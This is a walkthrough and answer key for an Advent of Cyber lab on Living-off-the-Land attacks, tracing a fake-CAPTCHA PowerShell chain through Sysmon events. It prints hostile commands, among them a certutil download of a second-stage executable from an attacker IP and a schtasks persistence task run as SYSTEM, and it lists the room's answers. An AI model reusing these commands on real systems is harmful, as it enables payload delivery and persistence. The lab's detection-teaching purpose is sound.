# Advent of Cyber 2026 — Day 18: Homemade

**Room theme:** Living Off the Land (LOtL)  
**Coverage:** Detailed walkthrough of the introduction and Tasks 3–5, based on the available lab notes. Details for Tasks 1–2 and part of Task 5 were not provided.


## Quick answer key

| Section | Question topic | Correct answer |
|---|---|---|
| LOtL introduction | Windows LOLBin catalog | **`LOLBAS`** |
| Task 3 | Parent process of PowerShell | **`explorer.exe`** |
| Task 3 | First-stage download URL | **`http://179.197.236.7/update.ps1`** |
| Task 3 | Run downloaded script in memory | **`IEX`** |
| Task 4 | `certutil` download options | **`-urlcache -split -f`** |
| Task 4 | Second-stage file path | **`C:\Windows\stage2.exe`** |
| Task 5 | Persistence utility | **`schtasks.exe`** |
| Task 5 | Scheduled-task run-as context | **`SYSTEM`** |


## Scenario

The room describes an attacker who tricks Marge into pasting an encoded PowerShell command from a fake CAPTCHA page. The chain then uses Windows tools to retrieve a script, download a second-stage executable, and configure persistence with a scheduled task.

The investigation is performed on a Windows lab host using Event Viewer and Sysmon logs. The main skill is to correlate process, network, and file events by time, process ID, parent process, and user context. A process name alone rarely tells the whole story.

## Concepts introduced

### Living Off the Land

**Living Off the Land (LOtL)** means using tools or components already available on a system to perform actions that an attacker might otherwise implement with custom malware. This can reduce the number of unfamiliar files introduced to a host and make activity resemble routine administration.

The room calls out why this can challenge defenses:

- A Windows utility may be digitally signed by Microsoft or another trusted vendor. That signature identifies the publisher; it does not prove that a particular use is benign.
- Signature-based antivirus is strongest when it can match known malicious files. It may not recognize misuse of a legitimate binary by its filename alone.
- Administrative tools such as PowerShell, `certutil.exe`, and `schtasks.exe` can appear in normal environments. Parent process, command-line arguments, user, destination, and resulting system changes add the context needed to judge their use.
- Some script content may run from memory and leave no separate script file, although later stages can still write files to disk.

The introduction asks for the project that catalogs Windows LOLBins and documented abuse techniques. The room marks **LOLBAS** as correct. It mentions **GTFOBins** as the Unix/Linux counterpart.

## Investigation method used in the room

For each supplied log, use this basic Event Viewer workflow:

1. Open the corresponding `.evtx` file from the Windows Desktop, or select its matching name under **Saved Logs** in Event Viewer.
2. Check the log name before interpreting events. The lab contains separate `task3-logs`, `task4-logs`, and `task5-logs` entries.
3. Use the **Event ID** column to find the event type requested in the task.
4. Select an event and read its event data. Use the **General** view for a readable summary; inspect the event fields/details when you need values such as `ProcessId`, `ParentProcessId`, `Image`, `CommandLine`, `DestinationIp`, or `TargetFilename`.
5. Record the timestamp and process identifiers. Compare them across events: a matching process ID ties activity to a process, while a matching parent ID ties a child process to its launcher.
6. Build a sequence from process creation to network connection and, when present, file creation. A single event is a clue; matching events form stronger evidence.

The investigation uses these Sysmon event types:

| Event ID | Meaning in this investigation | Fields to compare |
|---|---|---|
| 1 | Process Create | `UtcTime`, `Image`, `ProcessId`, `ProcessGuid`, `ParentImage`, `ParentProcessId`, `User`, `CommandLine` |
| 3 | Network Connection | `UtcTime`, `Image`, `ProcessId`, `User`, `SourceIp`, `DestinationIp`, `DestinationHostname`, `DestinationPort`, `DestinationPortName` |
| 11 | File Create | `UtcTime`, `Image`, `ProcessId`, `TargetFilename` |

## Task 3 — Investigating the Living Off the Land execution

### Step 1: Open `task3-logs.evtx`

On the Windows lab host, open `task3-logs.evtx` from the Desktop in Event Viewer and make sure the `task3-logs` saved log is selected. The log contains two relevant entries: a Sysmon Event ID 1 process-creation event and an Event ID 3 network-connection event.

### Step 2: Read the Event ID 1 process record

Select the Event ID 1 entry and inspect the process data. The record contains:

- **Image:** `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe` (shown as `powershell.exe` in the room question);
- **ProcessId:** `5624`;
- **User:** `WAREVILLE-DKSTP\Administrator`;
- **Parent process:** `explorer.exe`;
- **Event time:** `2026-07-23 12:24:33.056` UTC, as shown in the event data.

The parent process answers the room question: **`explorer.exe`**. The room explains that Marge pasted the command into the Windows Run dialog, which accounts for Explorer starting PowerShell. This relationship is not automatically malicious; the suspicious context is the fake CAPTCHA lure plus the execution options and follow-on behavior.

### Step 3: Interpret the PowerShell execution clues

The room’s signal summary describes these command characteristics:

- **`-EncodedCommand` / `-enc` / `-ec`:** the command is Base64-encoded, making it harder to review with simple text searches. Encoding is not encryption; once decoded, the content can be inspected.
- **`-w hidden`:** requests that the PowerShell window be hidden from the interactive user.
- **`-nop`:** abbreviation for `-NoProfile`; PowerShell starts without loading the user's profile.
- **`IEX (...)`:** `IEX` is the alias for `Invoke-Expression`; it evaluates the supplied text as PowerShell code.
- **`.DownloadString(...)`:** the `WebClient` call retrieves a response as text. Passing that text into `IEX` causes it to be evaluated in the PowerShell session rather than first saving the first-stage script as a normal file.

The answer checkpoint asks which command ran the downloaded script directly in memory. The room marks **`IEX`** as correct. The encoded Base64 blob itself is not reproduced in this write-up.

### Step 4: Decode and record the first-stage URL

The decoded script refers to this defanged URL:

```text
hxxp://179[.]197[.]236[.]7/update.ps1
```

Defanging prevents accidental navigation. The room answer field gives `http://179.197.236.7/update.ps1` and marks it correct. The URL identifies the requested first-stage script; it does not, by itself, establish what the script contains.

### Step 5: Correlate the Event ID 3 network record

Select the Sysmon Event ID 3 entry and compare its process ID to the PowerShell Event ID 1 record. The Event ID 3 record includes **ProcessId 5624** and `powershell.exe`, tying the connection to the PowerShell process.

The displayed network details are:

| Field | Value shown in the lab |
|---|---|
| Event time | `2026-07-23 12:24:33.938` UTC |
| ProcessId | `5624` |
| User | `WAREVILLE-DKSTP\Administrator` |
| Source IP | `10.82.79.212` |
| Destination IP | `179[.]197[.]236[.]7` |
| Destination hostname | `srv1849555.hstgr.cloud` |
| Destination port | `80` (`http`) |

The match on ProcessId is important: it shows that the connection was made by the PowerShell process observed in Event ID 1. The hostname, IP, and port provide network context for the request. Treat these as lab indicators, not proof of attribution.

**Task 3 answers shown:** parent process — `explorer.exe`; URL — `http://179.197.236.7/update.ps1`; in-memory execution command — `IEX`.

## Task 4 — Downloading the malicious executable

### Step 6: Understand the second stage and LOLBin

The room says `update.ps1` has one job: fetch the real second-stage executable. It uses **`certutil.exe`**, a built-in Windows certificate utility, as the downloader. The introduction also names `bitsadmin.exe`, `curl.exe`, and `mshta.exe` as other legitimate Windows tools that can be abused to retrieve content.

The logged command line is represented below with the URL defanged:

```text
certutil.exe -urlcache -split -f hxxp://179[.]197[.]236[.]7/stage2.exe C:\Windows\stage2.exe
```

The answer asks for the `certutil` flag combination: **`-urlcache -split -f`**. The URL is the requested second-stage file, and `C:\Windows\stage2.exe` is the intended local destination. This is the point where the chain moves from the first-stage script being evaluated in memory to a separate executable being written to disk.

### Step 7: Open `task4-logs.evtx`

Open `task4-logs.evtx` from the Desktop, then select `task4-logs` in Event Viewer. The log contains three relevant Sysmon event types:

- **Event ID 1:** creation of `certutil.exe`;
- **Event ID 3:** the network connection made by `certutil.exe`;
- **Event ID 11:** creation of the downloaded file.

Check that the selected saved log is `task4-logs` before reading the records. The intended analysis is to connect all three events, rather than relying only on the `certutil.exe` process name.

### Step 8: Inspect the Event ID 1 `certutil.exe` process event

The process-creation record contains these values:

- **Image:** `C:\Windows\System32\certutil.exe`;
- **ProcessId:** `5764`;
- **Parent image:** `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`;
- **ParentProcessId:** `5624`;
- **User:** `WAREVILLE-DKSTP\Administrator`;
- **Integrity level:** `High`;
- **Event time:** `2026-07-23 12:24:34.469` UTC;
- **Command line:** includes `-urlcache -split -f`, the stage-two URL, and `C:\Windows\stage2.exe`.

The parent-process link is the bridge to Task 3: PID 5624 (PowerShell) started PID 5764 (`certutil.exe`). The command arguments explain what `certutil.exe` was doing. The signed, familiar utility is being used as a downloader, so the full process chain and arguments matter more than the binary name alone.

### Step 9: Match the Event ID 3 connection

Select the Task 4 Event ID 3 record and verify that it belongs to **`certutil.exe`, ProcessId 5764**. The Event ID 3 record shows a TCP connection to destination IP `179[.]197[.]236[.]7`, hostname `srv1849555.hstgr.cloud`, and destination port 80 (`http`). The event data ties the network request to the downloader process.

### Step 10: Confirm the file with Event ID 11

Select the Event ID 11 file-creation record. The Event ID 11 record gives:

```text
TargetFilename: C:\Windows\stage2.exe
```

The Event ID 11 record places the file creation at `2026-07-23 12:24:42.121` UTC and identifies `certutil.exe` as the process associated with the download. This confirms that the second-stage file was written to the target path shown in the command line.

These three records support the sequence: `certutil.exe` starts with download arguments → it connects to the remote server → the target file appears on disk. The room marks both the flags and destination path answers correct.

**Task 4 answers shown:** downloader — `certutil.exe`; flags — `-urlcache -split -f`; file path — `C:\Windows\stage2.exe`.

## Task 5 — Keeping access

### Step 11: Open `task5-logs.evtx`

Open `task5-logs.evtx` from the Desktop and select the matching `task5-logs` entry in Event Viewer. The available Task 5 record is a Sysmon Event ID 1 process-creation event. The room text explains that the attacker creates a scheduled task to run the downloaded executable at user logon.

### Step 12: Inspect the scheduled-task command line

The event identifies the process image as:

```text
C:\Windows\System32\schtasks.exe
```

The recorded command line is:

```text
schtasks.exe /create /sc onlogon /tn WindowsUpdateCheck /tr C:\Windows\stage2.exe /ru SYSTEM /f
```

The parts of the command explain the persistence configuration:

| Argument | Meaning in this event |
|---|---|
| `/create` | Create a scheduled task. |
| `/sc onlogon` | Trigger the task when a user logs on. |
| `/tn WindowsUpdateCheck` | Set a plausible-sounding task name. |
| `/tr C:\Windows\stage2.exe` | Configure the task to run the downloaded executable. |
| `/ru SYSTEM` | Configure the task to run as the SYSTEM account. |
| `/f` | Force creation without an interactive confirmation prompt. |

The name resembles a routine Windows update check, while the task action points to the executable downloaded in Task 4. The logon trigger provides a way to run it again, and the `SYSTEM` context is highly privileged. Together, these details reveal the persistence intent. The answer fields show **`schtasks.exe`** as the native Windows utility and **`SYSTEM`** as the task's run-as context.

The available Task 5 details include the creation command and the room's explanation, but no later event proving that the scheduled task executed. This write-up records the task configuration, not a later successful run.

## Reconstructed event timeline

The timestamps below come from the supplied lab data and are shown in UTC by the Sysmon `UtcTime` field.

| Time (UTC) | Log / Event | Process or evidence | Interpretation |
|---|---|---|---|
| `12:24:33.056` | Task 3 / Sysmon 1 | PowerShell PID `5624`, parent `explorer.exe`, Administrator context | Initial encoded PowerShell execution. |
| `12:24:33.938` | Task 3 / Sysmon 3 | PowerShell PID `5624` connects to `179[.]197[.]236[.]7:80` | The process requests the first-stage script. |
| `12:24:34.469` | Task 4 / Sysmon 1 | `certutil.exe` PID `5764`, parent PowerShell PID `5624` | First-stage PowerShell launches the LOLBin downloader. |
| `12:24:34.469` (shown) | Task 4 / Sysmon 3 | `certutil.exe` PID `5764` connects to the same destination on port 80 | The downloader makes the second-stage request. |
| `12:24:42.121` | Task 4 / Sysmon 11 | File created at `C:\Windows\stage2.exe` | The second-stage executable is written to disk. |
| `12:24:42.648` | Task 5 / Sysmon 1 | `schtasks.exe` creates `WindowsUpdateCheck` | A logon-triggered task is configured to run as SYSTEM. |

The Task 4 process and network events have the same displayed time. Do not infer sub-second ordering from equal timestamps; the process ID, command line, destination, and file-creation event establish the relationship.

## Full attack chain

1. A fake CAPTCHA page persuades the user to paste a command.
2. `explorer.exe` starts PowerShell, consistent with the room's Run-dialog explanation.
3. PowerShell uses encoded and hidden execution options, then retrieves `update.ps1` and passes the returned text to `IEX`.
4. The PowerShell process (PID 5624) connects to the external lab address over HTTP.
5. The first-stage script launches `certutil.exe` (PID 5764) with download options to retrieve `stage2.exe`.
6. Sysmon Event ID 3 records the `certutil.exe` connection; Event ID 11 records `C:\Windows\stage2.exe` being created.
7. `schtasks.exe` configures a task named `WindowsUpdateCheck` to run `C:\Windows\stage2.exe` at logon as `SYSTEM`.

## Defensive analysis: why the chain is suspicious

| Signal | What to validate | Why it matters |
|---|---|---|
| Explorer launches encoded PowerShell | Parent/child relationship, user, time, and full command line | Consistent with the fake-CAPTCHA / Run-dialog lure described in the room. |
| Hidden and encoded PowerShell | `-EncodedCommand`, `-w hidden`, `-nop`, and use of `IEX` | Hides intent from casual observation and makes simple string matching less effective. These are clues, not conclusive proof on their own. |
| PowerShell downloads script text | `DownloadString` behavior and Event ID 3 network record for PID 5624 | Connects script retrieval to the initiating process. The first-stage script is not necessarily written as a file. |
| PowerShell launches `certutil.exe` | Parent PID 5624, child PID 5764, command-line flags, and destination | Shows a trusted Windows utility being used in an unusual role as a web downloader. |
| `certutil.exe` connects to the same host | Event ID 3 process ID, destination IP/hostname, and port | Corroborates the second-stage download. `certutil.exe` alone can be normal; the chain makes this instance suspicious. |
| File appears at `C:\Windows\stage2.exe` | Event ID 11 target filename and process association | Confirms the second-stage executable was written to disk. The whole chain is not fileless. |
| Scheduled task runs at logon as SYSTEM | Task name, trigger, task action, and run-as account | Indicates persistence and privileged execution; the plausible task name can blend into normal administration. |

The room contrasts file-signature detection with behavior-based analysis. The first-stage script can execute in memory and avoid appearing as a conventional downloaded script file. However, process creation, network connections, the second-stage file, and scheduled-task configuration all leave observable evidence. A trusted digital signature is not a verdict on how a binary is being used.

For a defensive investigation, preserve the EVTX files, note the correct log and event IDs, correlate process IDs and parent IDs, compare UTC timestamps, and retain the exact command lines, destination details, file path, and scheduled-task settings. Treat the IP address and hostname as indicators from this exercise, not as proof of who operated the server.

## Task questions and answers

The questions and accepted answers provided for the room are listed below.

### LOtL introduction

**Question:** What is the name of the project that catalogs known Windows LOLBins and their documented abuse techniques?

**Correct answer:** `LOLBAS`

**Why:** LOLBAS documents Windows binaries and known ways they may be abused. The room names GTFOBins as its Unix/Linux counterpart.

### Task 3 — Investigating the Living Off the Land execution

**Question:** Which process is the parent of `powershell.exe` in the Sysmon log?

**Correct answer:** `explorer.exe`

**Why:** The room explains that the command was pasted through the Windows Run dialog, which is consistent with Explorer launching PowerShell.

**Question:** After decoding the Base64 command, what URL does the script attempt to download from?

**Correct answer:** `http://179.197.236.7/update.ps1`

**Why:** This is the first-stage PowerShell script address shown in the decoded command. It is defanged elsewhere in this README to prevent accidental navigation.

**Question:** Which PowerShell command did the attacker use to run the downloaded script directly in memory?

**Correct answer:** `IEX`

**Why:** `IEX` is PowerShell's alias for `Invoke-Expression`, which evaluates the downloaded text as PowerShell code.

### Task 4 — Downloading the malicious executable

**Question:** What `certutil` flag combination is being abused here to download a file instead of caching a certificate?

**Correct answer:** `-urlcache -split -f`

**Why:** These are the options visible in the `certutil.exe` command line used to retrieve the second-stage file.

**Question:** Where is the file written to disk as a result of the command?

**Correct answer:** `C:\Windows\stage2.exe`

**Why:** This is the destination path shown in the process command line and the Sysmon file-creation event.

### Task 5 — Keeping access

**Question:** What native Windows utility is used to establish persistence in this stage?

**Correct answer:** `schtasks.exe`

**Why:** The process event identifies `schtasks.exe` as the utility creating the scheduled task.

**Question:** What user context does the scheduled task run as?

**Correct answer:** `SYSTEM`

**Why:** The task command line includes `/ru SYSTEM`, which sets the run-as account.

These are the visible room answer checkpoints, not flags or credentials. Tasks 1 and 2 were not included in the available notes, so their questions and answers are not reconstructed here.

## Coverage and limits

- The available lab notes cover the LOtL introduction and provide detailed evidence for Tasks 3, 4, and 5.
- No details for Tasks 1 and 2 were provided, so their steps and answers are not invented here.
- The available Task 5 record shows scheduled-task creation, not a later execution of the task.
- The event map mentions a bonus mobile game, but no gameplay steps or result are shown.
- The first-stage URL is defanged in this README. The Base64 PowerShell blob and any flags or credentials are omitted.

---

<p align="center">Author<br><strong>Gresa Hisa</strong></p>
